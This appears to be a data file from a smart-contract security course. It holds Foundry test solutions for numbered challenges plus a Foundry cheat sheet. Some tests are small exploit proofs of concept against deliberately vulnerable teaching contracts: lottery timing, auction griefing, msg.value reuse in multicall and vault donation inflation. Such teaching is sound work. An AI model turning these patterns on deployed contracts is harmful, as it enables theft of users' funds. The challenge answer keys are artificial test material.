    LotteryAttacker attacker;

    function setUp() public {
        lottery = new Lottery();
        attacker = new LotteryAttacker(lottery);
        vm.deal(address(lottery), 10 ether);
        vm.deal(address(attacker), 1 ether);
    }

    function test_AttackerNeverLoses() public {
        for (uint256 t = 1; t < 1000; t++) {
            vm.warp(t);
            attacker.attack();
            if (address(attacker).balance > 1 ether) break;
        }
        assertGt(address(attacker).balance, 1 ether); // it won, and it never paid for a losing round
    }
}` },
  "3.5": { base: "solution", note: "`makeAddrAndKey` and `vm.sign` let the test play the trusted signer. Submitting the same signature twice proves the nonce stops replay.", code: String.raw`import "forge-std/Test.sol";
import {Voucher} from "../src/Voucher.sol"; // the FIXED version (nonce in the hash)

contract VoucherTest is Test {
    Voucher voucher;
    address signer;
    uint256 signerKey;
    address user = makeAddr("user");

    function setUp() public {
        (signer, signerKey) = makeAddrAndKey("signer");
        voucher = new Voucher(signer);
        vm.deal(address(voucher), 10 ether);
    }

    function _sign(address who, uint256 amount, uint256 nonce) internal view returns (uint8 v, bytes32 r, bytes32 s) {
        bytes32 hash = keccak256(abi.encodePacked(who, amount, nonce, address(voucher), block.chainid));
        bytes32 digest = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", hash));
        (v, r, s) = vm.sign(signerKey, digest);
    }

    function test_RevertWhen_SignatureIsReplayed() public {
        (uint8 v, bytes32 r, bytes32 s) = _sign(user, 1 ether, 0);

        vm.startPrank(user);
        voucher.claim(1 ether, v, r, s);       // first use works
        vm.expectRevert("bad sig");
        voucher.claim(1 ether, v, r, s);       // replay: the nonce moved, so the signature no longer verifies
        vm.stopPrank();

        assertEq(user.balance, 1 ether);
    }
}` },
  "3.11": { base: "solution", note: "Both protections get a test: the deadline and the minimum output.", code: String.raw`import "forge-std/Test.sol";
import {Swapper} from "../src/Swapper.sol";

contract SwapperTest is Test {
    Swapper swapper;

    function setUp() public {
        swapper = new Swapper();
        vm.warp(1000);
    }

    function test_SwapWithinLimits() public {
        uint256 out = swapper.swap(100, 100, block.timestamp + 1);
        assertEq(out, 100);
    }

    function test_RevertWhen_DeadlinePassed() public {
        vm.expectRevert(Swapper.Expired.selector);
        swapper.swap(100, 100, block.timestamp - 1);
    }

    function test_RevertWhen_OutputBelowMinimum() public {
        vm.expectRevert(abi.encodeWithSelector(Swapper.TooLittleReceived.selector, 100, 101));
        swapper.swap(100, 101, block.timestamp + 1);
    }
}` },
  "4.1": { base: "code", note: "A griefing contract with no `receive()` makes every refund revert, so nobody can outbid it.", code: String.raw`import "forge-std/Test.sol";
import {Auction} from "../src/Auction.sol"; // the VULNERABLE push-refund version

contract Griefer {
    function bidOn(Auction a) external payable {
        a.bid{value: msg.value}();
    }
    // no receive(): refunding this contract always reverts
}

contract AuctionFreezeTest is Test {
    Auction auction;
    Griefer griefer;
    address alice = makeAddr("alice");

    function setUp() public {
        auction = new Auction();
        griefer = new Griefer();
        vm.deal(address(this), 1 ether);
        vm.deal(alice, 10 ether);
    }

    function test_GrieferFreezesTheAuction() public {
        griefer.bidOn{value: 1 ether}(auction);

        vm.prank(alice);
        vm.expectRevert();
        auction.bid{value: 2 ether}();   // the refund to the griefer reverts, so every later bid fails
    }
}` },
  "4.2": { base: "solution", note: "The same griefer against the pull-payment auction no longer blocks anyone, and gets only its own refund.", code: String.raw`import "forge-std/Test.sol";
import {Auction} from "../src/Auction.sol"; // the FIXED pull-payment version

contract Griefer {
    function bidOn(Auction a) external payable {
        a.bid{value: msg.value}();
    }
}

contract AuctionPullTest is Test {
    Auction auction;
    Griefer griefer;
    address alice = makeAddr("alice");

    function setUp() public {
        auction = new Auction();
        griefer = new Griefer();
        vm.deal(address(this), 1 ether);
        vm.deal(alice, 10 ether);
    }

    function test_GrieferCannotFreezeTheAuction() public {
        griefer.bidOn{value: 1 ether}(auction);

        vm.prank(alice);
        auction.bid{value: 2 ether}();                    // no longer reverts

        assertEq(auction.highestBidder(), alice);
        assertEq(auction.pendingReturns(address(griefer)), 1 ether);
    }

    function test_OutbidBidderWithdrawsTheirRefund() public {
        auction.bid{value: 1 ether}();
        vm.prank(alice);
        auction.bid{value: 2 ether}();

        auction.withdrawRefund();
        assertEq(address(this).balance, 1 ether);
        assertEq(auction.pendingReturns(address(this)), 0);
    }

    receive() external payable {}
}` },
  "4.3": { base: "solution", note: "Test the real deployment shape: a proxy that delegatecalls the logic. Initialization works once through the proxy and the bare implementation is locked.", code: String.raw`import "forge-std/Test.sol";
import {Logic} from "../src/Logic.sol";

contract MiniProxy {
    address public immutable implementation;

    constructor(address impl) {
        implementation = impl;
    }

    fallback() external payable {
        (bool ok, bytes memory data) = implementation.delegatecall(msg.data);
        if (!ok) {
            assembly { revert(add(data, 32), mload(data)) }
        }
        assembly { return(add(data, 32), mload(data)) }
    }
}

contract LogicTest is Test {
    Logic logic;
    Logic viaProxy;
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    function setUp() public {
        logic = new Logic();
        viaProxy = Logic(address(new MiniProxy(address(logic))));
    }

    function test_InitializesOnceThroughTheProxy() public {
        viaProxy.initialize(alice);
        assertEq(viaProxy.owner(), alice);

        vm.expectRevert("already initialized");
        viaProxy.initialize(bob);
    }

    function test_RevertWhen_InitializingTheBareImplementation() public {
        vm.prank(bob);
        vm.expectRevert("already initialized");
        logic.initialize(bob);
    }
}` },
  "4.6": { base: "solution", note: "A mock feed lets you test fresh, stale and bad answers. `vm.warp` ages the data.", code: String.raw`import "forge-std/Test.sol";
import {PriceReader, AggregatorV3Interface} from "../src/PriceReader.sol";

contract MockFeed is AggregatorV3Interface {
    int256 public answer;
    uint256 public updatedAt;

    function set(int256 a, uint256 t) external {
        answer = a;
        updatedAt = t;
    }

    function latestRoundData() external view returns (uint80, int256, uint256, uint256, uint80) {
        return (1, answer, updatedAt, updatedAt, 1);
    }
}

contract PriceReaderTest is Test {
    MockFeed feed;
    PriceReader reader;

    function setUp() public {
        vm.warp(1_000_000);
        feed = new MockFeed();
        reader = new PriceReader(feed);
    }

    function test_ReturnsAFreshPrice() public {
        feed.set(2000e8, block.timestamp);
        assertEq(reader.price(), 2000e8);
    }

    function test_RevertWhen_PriceIsStale() public {
        feed.set(2000e8, block.timestamp);
        vm.warp(block.timestamp + 1 hours + 1);
        vm.expectRevert("stale price");
        reader.price();
    }

    function test_RevertWhen_AnswerIsNotPositive() public {
        feed.set(0, block.timestamp);
        vm.expectRevert("bad price");
        reader.price();
    }
}` },
  "4.7": { base: "solution", note: "Simulates the donation by writing to storage, then checks the victim still gets shares. Against a vault without the offset, `minted` would be 0.", code: String.raw`import "forge-std/Test.sol";
import {Vault} from "../src/Vault.sol";

contract VaultInflationTest is Test {
    Vault vault;
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    function setUp() public {
        vault = new Vault();
    }

    function test_DonationCannotZeroOutTheVictim() public {
        vm.prank(attacker);
        vault.deposit(1);                                   // tiny first deposit

        // the "donation": raise totalAssets (storage slot 1) without minting shares
        vm.store(address(vault), bytes32(uint256(1)), bytes32(vault.totalAssets() + 10_000e18));

        vm.prank(victim);
        uint256 minted = vault.deposit(9_999e18);

        assertGt(minted, 0);                                // the naive vault would mint 0 here
    }

    function test_RevertWhen_DepositMintsZeroShares() public {
        vm.expectRevert(Vault.ZeroShares.selector);
        vault.deposit(0);
    }
}` },
  "4.9": { base: "solution", note: "Time-travel tests for the whole lifecycle: queue, too early, executable, and access control.", code: String.raw`import "forge-std/Test.sol";
import {Timelock} from "../src/Timelock.sol";

contract TimelockTest is Test {
    Timelock tl;
    bytes32 id = keccak256("upgrade-v2");
    address stranger = makeAddr("stranger");

    function setUp() public {
        tl = new Timelock(); // this test contract is the admin
    }

    function test_RevertWhen_StrangerQueues() public {
        vm.prank(stranger);
        vm.expectRevert(Timelock.NotAdmin.selector);
        tl.queue(id);
    }

    function test_RevertWhen_NotQueued() public {
        vm.expectRevert(Timelock.NotQueued.selector);
        tl.execute(id);
    }

    function test_RevertWhen_ExecutedBeforeTheDelay() public {
        tl.queue(id);
        uint256 eta = tl.eta(id);
        vm.warp(eta - 1);
        vm.expectRevert(abi.encodeWithSelector(Timelock.TooEarly.selector, eta));
        tl.execute(id);
    }

    function test_ExecuteAfterTheDelay() public {
        tl.queue(id);
        vm.warp(block.timestamp + 2 days);

        vm.expectEmit(true, false, false, false);
        emit Timelock.Executed(id);
        tl.execute(id);

        assertEq(tl.eta(id), 0);
    }
}` },
  "5.1": { base: "lines", note: "Pin a rounding bug with a test that states the intended behavior. It fails on the buggy line and passes after the fix (`amount * FEE_BPS / BPS`).", code: String.raw`import "forge-std/Test.sol";
import {FeeVault} from "../src/FeeVault.sol";

contract FeeVaultTest is Test {
    FeeVault vault;

    function setUp() public {
        vault = new FeeVault();
    }

    function test_SmallDepositStillPaysAFee() public {
        vault.deposit(9_999);
        assertEq(vault.shares(address(this)), 9_970); // 0.30% of 9_999 is 29 (rounded down)
    }

    function testFuzz_FeeMatchesTheSpec(uint256 amount) public {
        amount = bound(amount, 1, 1e30);
        vault.deposit(amount);
        assertEq(vault.shares(address(this)), amount - (amount * 30) / 10_000);
    }
}` },
  "5.3": { base: "lines", note: "One ETH of `msg.value` is reused by ten delegatecalls, so ten deposits are credited for one payment.", code: String.raw`import "forge-std/Test.sol";
import {Exchange} from "../src/Exchange.sol";

contract ExchangeTest is Test {
    Exchange ex;
    address attacker = makeAddr("attacker");

    function setUp() public {
        ex = new Exchange();
        vm.deal(attacker, 1 ether);
        vm.deal(address(ex), 9 ether); // other users' money
    }

    function test_OneEthBuysTenEthOfCredit() public {
        bytes[] memory calls = new bytes[](10);
        for (uint256 i; i < 10; ++i) {
            calls[i] = abi.encodeCall(Exchange.deposit, ());
        }

        vm.prank(attacker);
        ex.multicall{value: 1 ether}(calls);

        assertEq(ex.credit(attacker), 10 ether);   // credited 10 ETH for paying 1
        assertEq(address(ex).balance, 10 ether);   // only 1 ETH actually arrived
    }
}` },
  "5.5": { base: "solution", note: "A mock token that burns 2% on every transfer proves the vault credits what arrived (98), not what was requested (100). Against the original buggy `deposit` this test fails.", code: String.raw`import "forge-std/Test.sol";
import {Vault, IERC20} from "../src/Vault.sol";

contract FeeToken {
    mapping(address => uint256) public balanceOf;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        balanceOf[from] -= amount;
        balanceOf[to] += amount - (amount * 2) / 100;   // 2% fee disappears
        return true;
    }
}

contract FeeTokenVaultTest is Test {
    FeeToken token;
    Vault vault;
    address alice = makeAddr("alice");

    function setUp() public {
        token = new FeeToken();
        vault = new Vault(IERC20(address(token)));
        token.mint(alice, 100e18);
    }

    function test_CreditsWhatArrived() public {
        vm.prank(alice);
        vault.deposit(100e18);

        assertEq(token.balanceOf(address(vault)), 98e18);
        assertEq(vault.balances(alice), 98e18);   // not 100e18
    }
}` },
  "5.11": { base: "solution", note: "Mock the three awkward token shapes plus a non-contract address. USDT-style tokens return nothing, and your library must accept that.", code: String.raw`import "forge-std/Test.sol";
import {SafeTransferLib} from "../src/SafeTransferLib.sol";

contract Harness {
    function send(address token, address to, uint256 amount) external {
        SafeTransferLib.safeTransfer(token, to, amount);
    }
}

contract NoReturnToken {
    function transfer(address, uint256) external {}                        // USDT style: returns nothing
}

contract FalseToken {
    function transfer(address, uint256) external pure returns (bool) { return false; }
}

contract RevertingToken {
    function transfer(address, uint256) external pure { revert("nope"); }
}

contract SafeTransferTest is Test {
    Harness h;

    function setUp() public {
        h = new Harness();
    }

    function test_AcceptsTokenThatReturnsNothing() public {
        h.send(address(new NoReturnToken()), address(1), 1);
    }

    function test_RevertWhen_TokenReturnsFalse() public {
        address t = address(new FalseToken());
        vm.expectRevert(SafeTransferLib.TransferFailed.selector);
        h.send(t, address(1), 1);
    }

    function test_RevertWhen_TokenReverts() public {
        address t = address(new RevertingToken());
        vm.expectRevert(SafeTransferLib.TransferFailed.selector);
        h.send(t, address(1), 1);
    }

    function test_RevertWhen_AddressIsNotAContract() public {
        vm.expectRevert(SafeTransferLib.TransferFailed.selector);
        h.send(address(0xdead), address(1), 1);
    }
}` },
};

/* ---------- Foundry cheat sheet (Roadmap tab) ---------- */
const FOUNDRY_KIT = [
  { title: "Commands you will use every day", rows: [
    ["forge init", "Create a project with src/, test/, script/ and foundry.toml."],
    ["forge build", "Compile your contracts."],
    ["forge test", "Run every test. Add -vv for logs, -vvv for stack traces on failures, -vvvv for every trace."],
    ["forge test --match-test NAME", "Run only matching tests. Also --match-contract and --match-path."],
    ["forge test --fuzz-runs 10000", "Run fuzz tests with more random inputs."],
    ["forge test --gas-report", "Show gas used per function."],
    ["forge snapshot --diff", "Save gas per test and see what changed after an edit."],
    ["forge coverage", "See which lines and branches your tests never reach."],
    ["forge inspect C storage-layout", "Print the storage slots of a contract (packing, proxies)."],
    ["forge test --fork-url $RPC", "Run tests against a copy of real chain state."],
    ["cast call, cast storage, cast sig", "Read chain data, read a storage slot, get a function selector."],
    ["anvil", "Start a local test chain."],
  ]},
  { title: "Cheatcodes (vm.*) and helpers", rows: [
    ["vm.prank(a) / vm.startPrank(a) / vm.stopPrank()", "Make the next call (or calls) come from address a. vm.prank(sender, origin) also sets tx.origin."],
    ["vm.deal(a, amount)", "Set an account's ETH balance."],
    ["deal(token, to, amount)", "Give someone ERC-20 tokens in a test (forge-std)."],
    ["vm.warp(ts) / vm.roll(n)", "Set block.timestamp or block.number."],
    ["vm.expectRevert(...)", "The next call must revert. Pass a selector, encoded error data, or a message. No argument means any revert."],
    ["vm.expectEmit(...)", "The next call must emit the event you emit right after setting this."],
    ["vm.assume(cond) / bound(x, min, max)", "Limit fuzz inputs. Prefer bound when most inputs would be rejected."],
    ["vm.load(a, slot) / vm.store(a, slot, v)", "Read or write raw storage. Useful for setup and for proving private data is public."],
    ["makeAddr(name) / makeAddrAndKey(name)", "Labeled test addresses, and a key for signing."],
    ["vm.sign(key, digest)", "Produce a signature (v, r, s) to test signature logic."],
    ["vm.etch / vm.mockCall", "Put code at an address, or fake what a call returns."],
    ["stdError.arithmeticError", "Expected revert data for an overflow or underflow panic."],
  ]},
  { title: "Which kind of test for what", rows: [
    ["Unit test", "One behavior, one assertion group. Happy path and every revert path."],
    ["Fuzz test", "Any function that does math, or accepts amounts. Parameters become random inputs."],
    ["Invariant test", "System-wide properties: solvency, conservation, access rules. Use a handler."],
    ["Fork test", "Integrations with real protocols and tokens at a pinned block."],
    ["Exploit PoC", "Prove a bug with numbers, then keep it as a regression test."],
    ["Gas snapshot", "Catch accidental gas regressions in CI."],
  ]},
  { title: "foundry.toml settings worth knowing", rows: [
    ["[fuzz] runs = 1000", "Fuzz iterations per test. Use more in CI."],
    ["[invariant] runs = 256, depth = 50", "Number of call sequences and calls per sequence."],
    ["[invariant] fail_on_revert = false", "Legitimate reverts inside a sequence do not fail the run (the default)."],
    ["solc = \"0.8.26\", optimizer = true", "Pin your compiler version and optimizer settings."],
    ["[profile.ci]", "A stricter profile for CI with more runs."],
  ]},
];

/* ---------- merge ---------- */
(function () {
  FMORE.forEach((c) => CHALLENGES.push(c));
  CHALLENGES.sort((a, b) => a.lv - b.lv || parseInt(a.id.split(".")[1], 10) - parseInt(b.id.split(".")[1], 10));
  CHALLENGES.forEach((c) => {
    const t = TESTS[c.id];
    if (t) { c.test = t.code; c.testNote = t.note; }
    if (c.type === "code" && /forge-std\/Test\.sol/.test(c.starter || "")) c.foundry = true;
  });

  /* Roadmap: replace the testing section with the new Foundry track */
  const testing = ROADMAP.find((s) => s.title === "Testing and tooling");
  if (testing) {
    testing.items = [
      { skill: "Your first tests: setUp, assertEq, cheatcodes", ids: ["1.10", "2.10"] },
      { skill: "Time, events and revert tests (warp, expectEmit, expectRevert)", ids: ["2.11", "2.9"] },
      { skill: "Several users and allowances (prank, makeAddr, panics)", ids: ["3.14"] },
      { skill: "Fuzz testing", ids: ["3.13"] },
      { skill: "Invariant testing with handlers and ghost variables", ids: ["4.12", "4.13", "5.8"] },
      { skill: "Exploit proofs of concept as tests", ids: ["5.14", "5.6", "2.2"] },
      { skill: "Fork tests, gas reports, coverage", note: "Practice outside: `forge test --fork-url`, `forge snapshot`, `forge coverage`." },
      { skill: "Static analysis and fuzzers (Slither, Echidna, Medusa)", note: "Practice outside: run Slither on every repo you publish and triage the output." },
      { skill: "Formal verification awareness (Halmos, Certora)", note: "Know what it is for and when to use it on critical invariants." },
      { skill: "Hardhat as well as Foundry", note: "Many teams still use Hardhat and TypeScript tests. Be able to read both." },
    ];
  }
})();
